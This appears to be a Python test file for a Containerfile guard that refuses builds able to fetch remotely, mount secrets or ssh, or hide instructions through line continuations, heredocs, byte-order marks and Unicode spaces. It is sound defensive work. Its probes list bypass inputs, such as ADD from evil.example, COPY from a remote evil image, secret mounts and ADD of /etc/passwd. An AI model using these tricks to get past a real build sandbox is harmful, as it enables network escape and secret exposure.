        """R-NONET2-P3-1, the three Containerfiles of the review: an empty line and a whitespace-only line after a continuation, a byte-order mark before the RUN, and a mark before a parser directive with a backtick continuation."""
        probes = {
            'empty line after a continuation': b'FROM scratch\nRUN \\\n\n--network=host curl http://example.com\n',
            'whitespace-only line after a continuation': b'FROM scratch\nRUN \\\n   \t\n--network=host curl http://example.com\n',
            'a BOM before the RUN': b'\xef\xbb\xbfRUN --network=host curl http://example.com\n',
            'a BOM before a directive': b'\xef\xbb\xbf# escape=`\nFROM scratch\nRUN `\n--network=host curl http://example.com\n',
            'a BOM before a syntax directive': b'\xef\xbb\xbf# syntax=docker.io/x/frontend:1\nFROM scratch\n',
            'a BOM in the middle': b'FROM scratch\n\xef\xbb\xbfRUN true\n',
            'a backtick escape': b'# escape=`\nFROM scratch\nRUN true\n',
        }
        for label, data in probes.items():
            with self.subTest(label):
                self.assertTrue(box.containerfile_problem(data), label)
                self.assertRefused(self.containerfile_build(data), 'Containerfile')

    def test_each_of_the_three_new_refusals_has_its_own_reason(self):
        self.assertIn('empty line', box.containerfile_problem(b'FROM scratch\nRUN \\\n\ncurl x\n'))
        self.assertIn('empty line', box.containerfile_problem(b'FROM scratch\nRUN \\  \n  \ncurl x\n'))
        self.assertIn('not ASCII', box.containerfile_problem(b'\xef\xbb\xbfFROM scratch\n'))
        self.assertIn('names', box.containerfile_problem(b'FROM scratch\nRUN echo "--SECURITY"\n'))
        self.assertIn('parser directive', box.containerfile_problem(b'# syntax=x\nFROM scratch\n'))
        self.assertIn('not ASCII', box.containerfile_problem(b'FROM scratch\nRUN \xff\n'))

    def test_a_line_separator_or_control_character_the_builder_reads_differently_is_refused(self):
        for label, text in {'form feed': 'FROM scratch\x0cRUN true\n', 'vertical tab': 'FROM scratch\x0bRUN true\n', 'a lone carriage return': 'FROM scratch\rRUN true\n',
                            'next line': 'FROM scratch\u0085RUN true\n', 'line separator': 'FROM scratch RUN true\n', 'paragraph separator': 'FROM scratch RUN true\n',
                            'zero width space': 'FROM scratch\nRUN tr​ue\n', 'a null': 'FROM scratch\nRUN true\x00\n'}.items():
            with self.subTest(label):
                self.assertTrue(box.containerfile_problem(text.encode('utf-8')), label)
        self.assertIsNone(box.containerfile_problem(b'FROM scratch\r\nRUN true\r\n'))          # CRLF alone is plain line ends

    def test_an_add_that_fetches_is_refused_and_a_local_add_is_not(self):
        """R-NONET2-P3-2: a remote ADD is fetched by the builder on the host, outside any box and its `--network=none`."""
        refused_adds = ['ADD https://example.com/payload /payload', 'ADD HTTPS://example.com/payload /payload', 'ADD http://169.254.1.2/x /x', 'ADD ftp://example.com/x /x',
                        'ADD git@github.com:org/repo.git /src', 'ADD GIT@github.com:org/repo.git /src', 'ADD /local https://example.com/x', 'ADD a.tar b https://example.com/x /d/',
                        'ADD --chown=0:0 https://example.com/x /x', 'ADD --checksum=sha256:' + 'a' * 64 + ' local.tar /x', 'ADD --keep-git-dir=true local /x',
                        'ADD some/repo.git /src', 'ADD some/repo.git#main /src', 'ADD $SOURCE /x', 'ADD ${SOURCE:-x} /x', 'ONBUILD ADD https://example.com/x /x',
                        'add https://example.com/x /x', 'ADD --link=true https://example.com/x /x', 'ADD ["https://example.com/x", "/x"]', 'ADD file:///etc/passwd /x']
        for line in refused_adds:
            with self.subTest(line):
                self.assertTrue(box.containerfile_problem(f'FROM scratch\n{line}\n'.encode()), line)
        self.assertTrue(box.containerfile_problem(b'FROM scratch\nADD \\\n  https://example.com/x \\\n  /x\n'))
        for line in ('ADD local.tar /x', 'ADD --chown=0:0 a b /d/', 'ADD context/file.txt /file.txt'):
            self.assertTrue(box.containerfile_problem(f'FROM scratch\n{line}\n'.encode()), line)

    def test_a_from_that_is_not_scratch_a_stage_or_pinned_is_refused(self):
        for line in ('FROM ubuntu', 'FROM ubuntu:latest', 'FROM docker.io/library/ubuntu', 'FROM docker.io/library/ubuntu:24.04', 'FROM ${BASE}', 'FROM $BASE', 'FROM quay.io/x/y@sha256:abc',
                     'FROM x@sha256:' + 'a' * 63, 'FROM --platform=linux/arm64 scratch', 'FROM --platform=$BUILDPLATFORM ' + self.PIN, 'FROM', 'FROM scratchy'):
            with self.subTest(line):
                self.assertTrue(box.containerfile_problem(f'{line}\n'.encode()), line)
        for text in (f'FROM {self.PIN}\n', f'FROM {self.PIN} AS base\nFROM base\n', 'FROM scratch AS src\nFROM src AS two\nFROM two\n', 'FROM ' + 'a' * 64 + '\n', 'FROM sha256:' + 'b' * 64 + '\n',
                     'from scratch as src\nfrom src\n'):
            with self.subTest(text):
                self.assertIsNone(box.containerfile_problem(text.encode()), text)
        self.assertTrue(box.containerfile_problem(b'FROM later\nFROM scratch AS later\n'), 'a stage named only after its use is not an earlier stage')

    def test_the_external_reviews_bypass_inputs_are_refused(self):
        """External review S-P2-1: every one of these returned None before (line continuations joined with a space, upper-case --mount keys, COPY not judged like ADD, a numeric --from out of range)."""
        probes = {
            'AD + D': 'FROM scratch\nAD\\\nD https://evil.example/a /a\n',
            'URL split after the scheme': 'FROM scratch\nADD https:/\\\n/evil.example/a /a\n',
            'URL split at the colon': 'FROM scratch\nADD http:\\\n//evil.example/a /a\n',
            'JSON URL split': 'FROM scratch\nADD ["https:/\\\n/evil.example/a", "/a"]\n',
            'RU + N ssh': 'FROM scratch\nRU\\\nN --mount=type=ssh id\n',
            'mount key split': 'FROM scratch\nRUN --mount=type=bind,fr\\\nom=docker.io/evil/img:latest,target=/x id\n',
            'CO + PY': 'FROM scratch\nCO\\\nPY --from=docker.io/evil/img:latest /a /b\n',
            'FR + OM': 'FR\\\nOM docker.io/evil/img:latest\n',
            'TYPE=ssh': 'FROM scratch\nRUN --mount=TYPE=ssh id\n',
            'TYPE=secret': 'FROM scratch\nRUN --mount=TYPE=secret,id=mysec id\n',
            'FROM= an image': 'FROM scratch\nRUN --mount=type=bind,FROM=docker.io/evil/img:latest,target=/x id\n',
            'Type= and From=': 'FROM scratch\nRUN --mount=Type=bind,From=docker.io/evil/img:latest,target=/x id\n',
            'COPY a URL': 'FROM scratch\nCOPY https://evil.example/payload /a\n',
            'COPY git@': 'FROM scratch\nCOPY git@github.com:evil/repo.git /a\n',
            'COPY --checksum': 'FROM scratch\nCOPY --checksum=sha256:0000 https://evil.example/a /a\n',
            'COPY --checksum alone': 'FROM scratch\nCOPY --checksum=sha256:0000 a /a\n',
            'COPY a .git source': 'FROM scratch\nCOPY some/repo.git /a\n',
            'COPY a variable': 'FROM scratch\nCOPY $SOURCE /a\n',
            'COPY --from= a variable': 'FROM scratch\nCOPY --from=$STAGE a /b\n',
            'COPY --from a number out of range': 'FROM scratch\nCOPY --from=5 a /b\n',
            'COPY --from itself': 'FROM scratch\nCOPY --from=0 a /b\n',
            'COPY --from the current alias': 'FROM scratch AS here\nCOPY --from=here a /b\n',
            'RUN --mount from a number out of range': 'FROM scratch\nRUN --mount=type=bind,from=7,target=/x id\n',
            'RUN --mount from itself': 'FROM scratch AS here\nRUN --mount=type=bind,from=here,target=/x id\n',
            'RUN --mount from the current number': 'FROM scratch\nFROM scratch\nRUN --mount=type=bind,from=1,target=/x id\n',
            'ONBUILD COPY a URL': 'FROM scratch\nONBUILD COPY https://evil.example/a /a\n',
            'a continuation in an ordinary instruction': 'FROM scratch\nLABEL a=b \\\n  c=d\n',
            'a continuation in a RUN': 'FROM scratch\nRUN true \\\n  && true\n',
            'a continuation after an unquoted heredoc': 'FROM scratch\nRUN <<EOF\ntrue \\\n  && true\nEOF\n',
            'a continuation after a dash heredoc': 'FROM scratch\nRUN <<-EOF\ntrue \\\n  && true\nEOF\n',
            'a continuation in a heredoc of another instruction': 'FROM scratch\nCOPY <<EOF /x\na \\\n b\nEOF\n',
            'a continuation after trailing blanks': 'FROM scratch\nRUN true \\ \t\n',
        }
        for label, text in probes.items():
            with self.subTest(label):
                self.assertTrue(box.containerfile_problem(text.encode()), label)
                self.assertRefused(self.containerfile_build(text), 'Containerfile')

    def test_a_line_continuation_is_allowed_only_in_the_body_of_the_heredoc_the_committed_files_use(self):
        body = "FROM scratch\nRUN <<'SCRIPT'\nset -eu\nprintf '%s\\n' \\\n    'a' \\\n    'b'\nSCRIPT\nLABEL a=b\n"
        self.assertIsNone(box.containerfile_problem(body.encode()))
        self.assertIsNone(box.containerfile_problem(("FROM scratch AS src\n" + body.replace("FROM scratch\n", "FROM scratch\n", 1).replace("RUN <<", "RUN --mount=type=bind,from=src,source=/,target=/ctx,ro <<")).encode()))
        # the terminator ends the body at the first line that is the tag once stripped; what follows is judged as instructions again
        self.assertTrue(box.containerfile_problem(body.replace("SCRIPT\nLABEL", "SCRIPT \nADD https://evil.example/a /a\nLABEL").encode()), 'an instruction after a lenient terminator')
        self.assertTrue(box.containerfile_problem(body.replace("SCRIPT\nLABEL", "SCRIPT\nADD https://evil.example/a /a\nLABEL").encode()))
        self.assertTrue(box.containerfile_problem(body.replace("'SCRIPT'", '"SCRIPT"').encode()), 'only the single-quoted form is a heredoc here')
        self.assertIn('ends inside a heredoc', box.containerfile_problem(("FROM scratch\nRUN <<'SCRIPT'\nset -eu\nprintf a \\\n b\n").encode()))
        # the same text is judged line by line when it is not a RUN heredoc
        self.assertTrue(box.containerfile_problem(body.replace('RUN <<', 'COPY <<').encode()))

    def test_the_bypass_files_of_the_second_external_review_are_refused(self):
        """External review S-P3-3 (a) and (b): the builder gives COPY and ADD heredocs too, ends a body only at the exact tag, and decodes JSON escapes before it fetches. Each of these was admitted before."""
        files = {
            'COPY heredoc hiding a RUN heredoc': "FROM scratch\nCOPY <<EOF /x\nRUN <<'X'\nEOF\nADD https://example.invalid/a /a\n",
            'ADD heredoc hiding a RUN heredoc': "FROM scratch\nADD <<EOF /x\nRUN <<'X'\nEOF\nADD https://example.invalid/a /a\n",
            'the same ending in a label': "FROM scratch\nCOPY <<EOF /x\nRUN <<'X'\nEOF\nLABEL probe=reached\n",
            'a body line that is the tag with a space': "FROM scratch\nRUN <<'EOF'\n EOF\nRUN <<'X'\nEOF\nADD https://example.invalid/a /a\n",
            'a body line that is the tag with a space and no end': "FROM scratch\nRUN <<'EOF'\n EOF\nRUN <<'X'\nADD https://example.invalid/a /a\n",
            'a body line that is the tag with a tab': "FROM scratch\nRUN <<'EOF'\n\tEOF\nRUN <<'X'\nEOF\nADD https://example.invalid/a /a\n",
            'ADD with JSON-escaped slashes': 'FROM scratch\nADD ["https:\\/\\/example.invalid\\/a", "\\/a"]\n',
            'ADD with unicode-escaped slashes': 'FROM scratch\nADD ["https:\\u002f\\u002fexample.invalid\\u002fa", "/a"]\n',
            'ADD with an escaped git address': 'FROM scratch\nADD ["git\\u0040github.com:org\\/repo", "/a"]\n',
            'ADD with an escaped .git': 'FROM scratch\nADD ["repo\\u002egit", "/a"]\n',
            'ADD with a plain JSON form': 'FROM scratch\nADD ["https://example.invalid/a", "/a"]\n',
            'ADD with a local JSON form': 'FROM scratch\nADD ["a", "/a"]\n',
            'ADD with an option and a JSON form': 'FROM scratch\nADD --chown=0:0 ["a", "/a"]\n',
            'COPY with escaped slashes': 'FROM scratch\nCOPY ["https:\\/\\/example.invalid\\/a", "\\/a"]\n',
            'COPY with a JSON form': 'FROM scratch\nCOPY ["a", "/a"]\n',
            'ADD with a backslash': 'FROM scratch\nADD a\\b /a\n',
            'ONBUILD ADD with escapes': 'FROM scratch\nONBUILD ADD ["https:\\/\\/example.invalid\\/a", "/a"]\n',
        }
        for label, text in files.items():
            with self.subTest(label):
                self.assertTrue(box.containerfile_problem(text.encode()), label)
                self.assertRefused(self.containerfile_build(text), 'Containerfile')

    def test_a_heredoc_is_only_the_one_exact_run_form_and_ends_only_at_its_exact_tag(self):
        good = "FROM scratch\nRUN <<'SCRIPT'\nset -eu\n  SCRIPT\nSCRIPT\nLABEL a=b\n"
        self.assertIsNone(box.containerfile_problem(good.encode()), 'a stripped match is not the end: the body goes on to the exact line')
        self.assertIsNone(box.containerfile_problem(good.replace('\n', '\r\n').encode()), 'CRLF line ends are the same lines')
        for label, text in {'COPY heredoc': 'FROM scratch\nCOPY <<EOF /x\nEOF\n', 'ADD heredoc': 'FROM scratch\nADD <<EOF /x\nEOF\n', 'COPY quoted': "FROM scratch\nCOPY <<'EOF' /x\nEOF\n",
                            'COPY dash': 'FROM scratch\nCOPY <<-EOF /x\nEOF\n', 'RUN unquoted': 'FROM scratch\nRUN <<EOF\ntrue\nEOF\n', 'RUN double quoted': 'FROM scratch\nRUN <<"EOF"\ntrue\nEOF\n',
                            'RUN dash': "FROM scratch\nRUN <<-'EOF'\ntrue\nEOF\n", 'RUN with a command after': "FROM scratch\nRUN <<'EOF' cat\ntrue\nEOF\n",
                            'a heredoc in a label': 'FROM scratch\nLABEL a=<<b\n', 'a heredoc in an echo': 'FROM scratch\nRUN echo <<x\n', 'a heredoc after ONBUILD': "FROM scratch\nONBUILD RUN <<'EOF'\ntrue\nEOF\n",
                            'the end of the file inside a body': "FROM scratch\nRUN <<'EOF'\ntrue\n", 'the tag with trailing blanks only': "FROM scratch\nRUN <<'EOF'\ntrue\nEOF \n",
                            'the tag in another case': "FROM scratch\nRUN <<'EOF'\ntrue\neof\n", 'a second heredoc inside a body that never ends': "FROM scratch\nRUN <<'A'\nRUN <<'B'\nA2\nB\n"}.items():
            with self.subTest(label):
                self.assertTrue(box.containerfile_problem(text.encode()), label)

    def test_a_stage_number_is_ascii_without_a_leading_zero_and_a_stage_name_is_one_the_builder_allows(self):
        two = 'FROM scratch AS a\nFROM scratch AS b\n'
        for number in ('00', '01', '000', '０', '٠', '+0', '-0', '0.0', '²', '0x0', '00000'):
            with self.subTest(number):
                self.assertTrue(box.containerfile_problem(f'{two}COPY --from={number} x /y\n'.encode()), number)
                self.assertTrue(box.containerfile_problem(f'{two}RUN --mount=type=bind,from={number},target=/x true\n'.encode()), number)
        self.assertIsNone(box.containerfile_problem(f'{two}COPY --from=0 x /y\n'.encode()))
        for name in ('０', 'Aé', '0', '1a', '-a', '_a'):
            with self.subTest(name):
                self.assertTrue(box.containerfile_problem(f'FROM scratch AS {name}\nFROM scratch\nCOPY --from={name} x /y\n'.encode()), name)
        self.assertIsNone(box.containerfile_problem('FROM scratch AS a.b-c_d1\nFROM scratch\nCOPY --from=a.b-c_d1 x /y\n'.encode()))

    def test_the_external_reviews_mount_bypass_inputs_are_refused(self):
        """External review S-P2-1 on `RUN --mount`: BuildKit and Buildah read the value as CSV, so quotes, a key given twice and a `--mount` without `=` all hid a secret, ssh or remote mount. Each was admitted."""
        two = 'FROM scratch\nFROM scratch\n'
        files = {
            'quoted whole value': 'FROM scratch\nRUN --mount="type=secret,id=mysec,target=/run/secrets/s" true\n',
            'quoted ssh': 'FROM scratch\nRUN --mount="type=ssh" true\n',
            'quoted key': 'FROM scratch\nRUN --mount="type"=secret,id=s true\n',
            'quoted from': 'FROM scratch\nRUN --mount=type=bind,"from=docker.io/evil/img:latest",target=/x true\n',
            'quoted in a heredoc RUN': "FROM scratch\nRUN --mount=\"type=secret,id=x\" <<'EOF'\necho hi\nEOF\n",
            'type twice': 'FROM scratch\nRUN --mount=type=secret,id=s,type=bind true\n',
            'from twice': two + 'RUN --mount=type=bind,from=docker.io/evil/img:latest,from=0,target=/x true\n',
            'from twice the other way': two + 'RUN --mount=type=bind,from=0,from=docker.io/evil/img:latest,target=/x true\n',
            'no equals': 'FROM scratch\nRUN --mount type=secret true\n',
            'single quotes': "FROM scratch\nRUN --mount='type=secret,id=s' true\n",
            'a backslash': 'FROM scratch\nRUN --mount=type=bind,target=/a\\,type=secret true\n',
            'an empty segment': 'FROM scratch\nRUN --mount=type=bind,,target=/x true\n',
            'a trailing comma': 'FROM scratch\nRUN --mount=type=bind,target=/x, true\n',
            'a leading comma': 'FROM scratch\nRUN --mount=,type=bind,target=/x true\n',
            'an empty value': 'FROM scratch\nRUN --mount= true\n',
            'only the option name': 'FROM scratch\nRUN --mount true\n',
            'a key without a value': 'FROM scratch\nRUN --mount=type=bind,target true\n',
            'a key with an empty value': 'FROM scratch\nRUN --mount=type=bind,target= true\n',
            'a doubled equals': 'FROM scratch\nRUN --mount=type=bind,target==/x true\n',
            'an unknown key': 'FROM scratch\nRUN --mount=type=bind,target=/x,evil=1 true\n',
            'a key of another type': 'FROM scratch\nRUN --mount=type=bind,target=/x,id=s true\n',
            'a tmpfs with a cache key': 'FROM scratch\nRUN --mount=type=tmpfs,target=/x,sharing=locked true\n',
            'a cache with a tmpfs key': 'FROM scratch\nRUN --mount=type=cache,target=/x,tmpfs-size=1 true\n',
            'a flag with a value': 'FROM scratch\nRUN --mount=type=bind,target=/x,ro=maybe true\n',
            'a flag twice': 'FROM scratch\nRUN --mount=type=bind,target=/x,ro,ro true\n',
            'a flag twice in two forms': 'FROM scratch\nRUN --mount=type=bind,target=/x,ro,ro=true true\n',
            'a flag and its opposite': 'FROM scratch\nRUN --mount=type=bind,target=/x,ro,rw true\n',
            'an unknown bare word': 'FROM scratch\nRUN --mount=type=bind,target=/x,evil true\n',
            'a space inside': 'FROM scratch\nRUN --mount=type=bind, target=/x true\n',
            'the option in upper case with a quote': 'FROM scratch\nRUN --MOUNT="type=ssh" true\n',
            'a percent escape': 'FROM scratch\nRUN --mount=type=bind,target=/x%2c%74ype=secret true\n',
            'a semicolon': 'FROM scratch\nRUN --mount=type=bind;type=secret true\n',
            'a second mount that is bad': 'FROM scratch\nRUN --mount=type=tmpfs,target=/t --mount=type=ssh true\n',
            'a repeated type with different case': 'FROM scratch\nRUN --mount=type=bind,TYPE=secret,id=s true\n',
            'ADD .git in a bracket form': 'FROM scratch\nADD ["repo.git", "/a"]\n',
            'COPY .git in a bracket form': 'FROM scratch\nCOPY ["repo.git", "/a"]\n',
            'ADD .git with a quote': 'FROM scratch\nADD "repo.git" /a\n',
            'ADD .git with a comma': 'FROM scratch\nADD a,repo.git /a\n',
        }
        for label, text in files.items():
            with self.subTest(label):
                self.assertTrue(box.containerfile_problem(text.encode()), label)
                self.assertRefused(self.containerfile_build(text), 'Containerfile')

    def test_each_layer_of_the_mount_reader_refuses_with_its_own_reason(self):
        """The layers back each other up (a quote also makes a key unknown): each is tested on an input only it catches, by its reason."""
        two = 'FROM scratch AS a\nFROM scratch\n'
        shape = 'not `type=bind,from=<stage>,source=/,target=/ctx,ro`'
        for text, reason in ((f'{two}RUN --mount true\n', 'without a value'), (f'{two}RUN --mount= true\n', 'without a value'),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,target="/ctx",ro true\n', 'outside letters'), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/c\\tx,ro true\n', 'outside letters'),
                             (f"{two}RUN --mount=type=bind,from=a,source=/,target='/ctx',ro true\n", 'outside letters'), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx%41,ro true\n', 'outside letters'),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,,target=/ctx,ro true\n', 'empty segment'), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,ro,\n', 'empty segment'),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,ro,type=bind true\n', 'twice'), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,ro,ro true\n', 'twice'),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,TYPE=bind,ro true\n', 'twice'),
                             (f'{two}RUN --mount=type=bind,from=a,source=/..,target=/ctx,ro true\n', 'URL or a `..`'), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx/..,ro true\n', 'URL or a `..`'),
                             (f'{two}RUN --mount=type=cache,id=../../x,target=/ctx true\n', 'URL or a `..`'), (f'{two}RUN --mount=type=bind,from=a,source=http://x/,target=/ctx,ro true\n', 'URL or a `..`'),
                             (f'{two}RUN --mount=type=cache,target=/c true\n', shape), (f'{two}RUN --mount=type=cache,target=/c,id=pip true\n', shape), (f'{two}RUN --mount=type=tmpfs,target=/t true\n', shape),
                             (f'{two}RUN --mount=type=secret,id=x true\n', shape), (f'{two}RUN --mount=type=ssh true\n', shape),
                             (f'{two}RUN --mount=type=bind,from=a,src=/,target=/ctx,ro true\n', shape), (f'{two}RUN --mount=type=bind,from=a,source=/,dst=/ctx,ro true\n', shape),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,destination=/ctx,ro true\n', shape), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx true\n', shape),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,rw true\n', shape), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,ro=true true\n', shape),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,readonly true\n', shape), (f'{two}RUN --mount=from=a,type=bind,source=/,target=/ctx,ro true\n', shape),
                             (f'{two}RUN --mount=type=bind,from=a,target=/ctx,source=/,ro true\n', shape), (f'{two}RUN --mount=type=bind,from=a,source=/x,target=/ctx,ro true\n', shape),
                             (f'{two}RUN --mount=type=bind,from=a,source=/,target=/other,ro true\n', shape), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/CTX,ro true\n', shape),
                             (f'{two}RUN --mount=type=BIND,from=a,source=/,target=/ctx,ro true\n', shape), (f'{two}RUN --mount=type=bind,from=a,source=/,target=/ctx,ro,bind-propagation=rshared true\n', shape),
                             (f'{two}RUN --mount=type=bind,source=/,target=/ctx,ro true\n', shape), (f'{two}RUN --mount=type=bind,from=,source=/,target=/ctx,ro true\n', shape),
                             (f'{two}RUN --mount=type=bind,from=ubuntu,source=/,target=/ctx,ro true\n', 'earlier stage'), (f'{two}RUN --mount=type=bind,from=1,source=/,target=/ctx,ro true\n', 'earlier stage'),
                             (f'{two}RUN --mount=type=bind,from=a=b,source=/,target=/ctx,ro true\n', 'earlier stage')):
            with self.subTest(text):
                self.assertIn(reason, box.containerfile_problem(text.encode()) or '', text)

    def test_exactly_the_committed_mount_is_accepted_and_nothing_else_of_its_kind(self):
        """The one `--mount` the committed Containerfiles use (the browsers image's Playwright install) is the only one accepted, with the keys in any case; both committed files pass."""
        two = 'FROM scratch AS a\nFROM scratch\n'
        exact = 'type=bind,from=a,source=/,target=/ctx,ro'
        for value in (exact, 'TYPE=bind,FROM=a,SOURCE=/,TARGET=/ctx,RO', 'Type=bind,From=a,Source=/,Target=/ctx,Ro', 'type=bind,from=0,source=/,target=/ctx,ro'):
            with self.subTest(value):
                self.assertIsNone(box.containerfile_problem(f'{two}RUN --mount={value} true\n'.encode()), value)
        self.assertIsNone(box.containerfile_problem(f"{two}RUN --mount={exact} <<'SCRIPT'\ntrue\nSCRIPT\n".encode()))
        for text in (f'{two}RUN --mount={exact} --mount={exact} true\n', f'{two}RUN --mount={exact} --mount=type=tmpfs,target=/t true\n'):
            self.assertTrue(box.containerfile_problem(text.encode()), text)         # a second mount is a second option: only the one string is the lane's
        committed = (DASHBOARD / 'images' / 'Containerfile.browsers').read_text()
        self.assertEqual([line for line in committed.splitlines() if '--mount' in line], ["RUN --mount=type=bind,from=src,source=/,target=/ctx,ro <<'SCRIPT'"])
        self.assertFalse([line for line in (DASHBOARD / 'images' / 'Containerfile.userspace').read_text().splitlines() if '--mount' in line])
        for name in ('Containerfile.userspace', 'Containerfile.browsers'):
            self.assertIsNone(box.containerfile_problem((DASHBOARD / 'images' / name).read_bytes()), name)

    def test_the_options_of_copy_and_add_are_a_closed_list_with_plain_values(self):
        """`--from`, `--chmod`, `--chown`, `--link`, `--parents` and `--exclude` have no CSV form: each is a flag or `NAME=value`. A quote or an escape in one is refused, and so is an option nobody listed."""
        two = 'FROM scratch AS a\nFROM scratch\n'
        for line in ('COPY --from=a x /y', 'COPY --chown=1000:1000 x /y', 'COPY --chmod=755 x /y', 'COPY --link x /y', 'COPY --link=true x /y', 'COPY --parents x /y', 'COPY --exclude=*.log x /y',
                     'COPY --from=a --chown=0:0 --chmod=644 --link x /y'):
            with self.subTest(line):
                self.assertIsNone(box.containerfile_problem(f'{two}{line}\n'.encode()), line)
        for line in ('COPY --from="a" x /y', "COPY --from='a' x /y", 'COPY --from=a,0 x /y', 'COPY --from=a;b x /y', 'COPY --chown="0:0" x /y', 'COPY --chmod=7"55" x /y', "COPY --exclude='x' x /y",
                     'COPY --from x /y', 'COPY --from= x /y', 'COPY --from=a --from=docker.io/evil/img x /y', 'COPY --from=docker.io/evil/img --from=a x /y', 'COPY --evil=1 x /y', 'COPY --mount=type=ssh x /y',
                     'COPY --security=insecure x /y', 'COPY --unpack x /y', 'ADD --from=a x /y', 'ADD --evil x /y', 'ADD --chown="0:0" x /y', 'ADD --link=x"y" x /y', 'ADD --checksum=sha256:0 x /y',
                     'ADD --keep-git-dir x /y', 'COPY --FROM=docker.io/evil/img x /y', 'COPY --from=Aé x /y'):
            with self.subTest(line):
                self.assertTrue(box.containerfile_problem(f'{two}{line}\n'.encode()), line)

    def test_a_unicode_space_is_not_a_blank_to_the_guard_and_the_text_must_be_ascii(self):
        """External review S-P2-1: `RUN<NBSP><<'EOF'` opened a heredoc for the guard (Unicode `\\s`, `strip()` and `split()`) and none for the builder, so the guard skipped lines the builder ran (an `ADD` of a URL, a secret
        mount, a `COPY` from a remote image). Both committed Containerfiles are ASCII, so any character outside ASCII is refused anywhere, and every blank, split and pattern of the parse is ASCII."""
        spaces = [' ', ' ', *(chr(code) for code in range(0x2000, 0x200b)), ' ', ' ', '　', '\u0085', ' ', ' ', '᠎', '​', '﻿']
        hidden = {
            'an ADD of a URL': 'FROM scratch\nRUN{s}<<\'EOF\'\nFROM scratch\nADD https://127.0.0.1:1/pwned /p\nEOF\n',
            'a secret mount': "FROM scratch\nRUN{s}<<'EOF'\nFROM scratch\nRUN --mount=type=secret,id=pwned,required=true true\nEOF\n",
            'a COPY from a remote image': "FROM scratch\nRUN{s}<<'EOF'\nFROM scratch\nCOPY --from=docker.io/evil/img:latest a /b\nEOF\n",
        }
        for label, template in hidden.items():
            for space in spaces:
                text = template.replace('{s}', space)
                with self.subTest(label=label, space=f'U+{ord(space):04X}'):
                    self.assertTrue(box.containerfile_problem(text.encode()), 'the guard admitted a file the builder runs differently')
        for label, template in hidden.items():                        # the same files with plain spaces: the heredoc is real, so the body is skipped and the file is the builder's too
            self.assertIsNone(box.containerfile_problem(template.replace('{s}', ' ').encode()), label)
        for label, text in {'between RUN and --mount': "FROM scratch\nRUN --mount=type=secret,id=x true\n", 'between ADD and its source': 'FROM scratch\nADD https://example.invalid/a /a\n',
                            'between FROM and its image': 'FROM docker.io/evil/img:latest\n', 'a leading blank': ' FROM scratch\nRUN true\n', 'a trailing blank': 'FROM scratch　\nRUN true\n',
                            'a letter that looks like one': 'FROM scratch\nRUN trueа\n', 'a word with a Kelvin sign': 'FROM scratch\nRUN --networK=host true\n', 'in a comment': 'FROM scratch\n#  \nRUN true\n',
                            'in a label': 'FROM scratch\nLABEL a="é"\n', 'a BOM at the start': '﻿FROM scratch\n', 'a Latin-1 byte': None}.items():
            with self.subTest(label):
                data = b'FROM scratch\nRUN \xe9\n' if text is None else text.encode()
                self.assertIn('not ASCII', box.containerfile_problem(data) or '', label)
        for name in ('Containerfile.userspace', 'Containerfile.browsers'):
            data = (DASHBOARD / 'images' / name).read_bytes()
            self.assertEqual(data.decode('ascii'), data.decode('utf-8'), name + ' is ASCII')
            self.assertIsNone(box.containerfile_problem(data), name)

    def test_the_regular_expressions_and_splits_of_the_containerfile_parse_are_ascii(self):
        self.assertEqual(len(box.CONTAINERFILE_PATTERNS), 10)
        for pattern in (*box.CONTAINERFILE_PATTERNS, *box.CONTAINERFILE_COPY_PATTERNS):
            self.assertTrue(pattern.flags & re.ASCII, pattern.pattern)
        self.assertEqual(box.containerfile_words('ADD x　y\tz  w'), ['ADD x　y', 'z', 'w'])
        self.assertEqual(box.containerfile_words(' \tFROM  scratch \r'), ['FROM', 'scratch'])
        self.assertIsNone(box.CONTAINERFILE_PATTERNS[5].fullmatch("RUN <<'EOF'"))
        self.assertIsNone(box.CONTAINERFILE_PATTERNS[5].fullmatch("RUN　--mount=x <<'EOF'"))
        self.assertTrue(box.CONTAINERFILE_PATTERNS[5].fullmatch("RUN\t--mount=x  <<'EOF'"))

    def test_a_proxy_value_of_a_host_call_is_printable_ascii_without_a_blank(self):
        for value in ('http://x\u00a0y', 'http://x\u3000y', 'http://x y', 'http://x\ty', 'http://\u00e9', 'https://', 'ftp://x'):
            with self.subTest(value), self.assertRaises(box.PodmanRefused):
                box.guard_command(box.host_command([box.PODMAN, 'ps'], wrapper=True, extra_env=(('http_proxy', value),)))
        box.guard_command(box.host_command([box.PODMAN, 'ps'], wrapper=True, extra_env=(('http_proxy', 'http://127.0.0.1:3128'),)))

    def test_a_copy_or_add_option_without_a_value_is_refused(self):
        """External review S-P3-1: `COPY --chown 0:0 --from=evil.invalid/pwned:latest a /b` passed, because `--chown` without `=` ended the option loop and the `--from` after it was never read."""
        two = 'FROM scratch AS a\nFROM scratch\n'
        for line in ('COPY --chown 0:0 --from=evil.invalid/pwned:latest a /b', 'COPY --chown a /b', 'COPY --chmod a /b', 'COPY --exclude a /b', 'COPY --from a /b', 'COPY --chown= a /b', 'COPY --chmod= a /b',
                     'COPY --exclude= a /b', 'COPY --from= a /b', 'ADD --chown a /b', 'ADD --chmod= a /b', 'ADD --exclude a /b', 'COPY --link=maybe a /b', 'COPY --parents=1 a /b', 'COPY --link= a /b'):
            with self.subTest(line):
                self.assertTrue(box.containerfile_problem(f'{two}{line}\n'.encode()), line)
        for line in ('COPY --link a /b', 'COPY --link=true a /b', 'COPY --link=false a /b', 'COPY --parents a /b', 'COPY --chown=0:0 --chmod=644 --exclude=x --from=a a /b'):
            with self.subTest(line):
                self.assertIsNone(box.containerfile_problem(f'{two}{line}\n'.encode()), line)

